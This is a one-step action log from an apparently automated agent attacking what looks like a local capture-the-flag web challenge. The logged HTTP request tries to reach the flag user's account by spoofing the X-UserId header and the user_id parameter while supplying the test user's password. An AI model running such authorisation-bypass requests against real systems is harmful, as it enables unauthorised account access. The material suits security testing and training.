# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 使用test用户的有效密码配合flag用户的ID尝试越权获取flag

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察响应是否包含flag或非302状态","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"X-UserId: 10052\nContent-Type: application/x-www-form-urlencoded","method":"POST","post-params":"username=flag\u0026password=test\u0026user_id=10052","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32784/password/flag"},"human_readable_thought":"使用test用户的有效密码配合flag用户的ID尝试越权获取flag","identifier":"fuzz_user_id_with_valid_password","next_movements":[{"id":"single_request_password_test","op":"doing"}]}
```

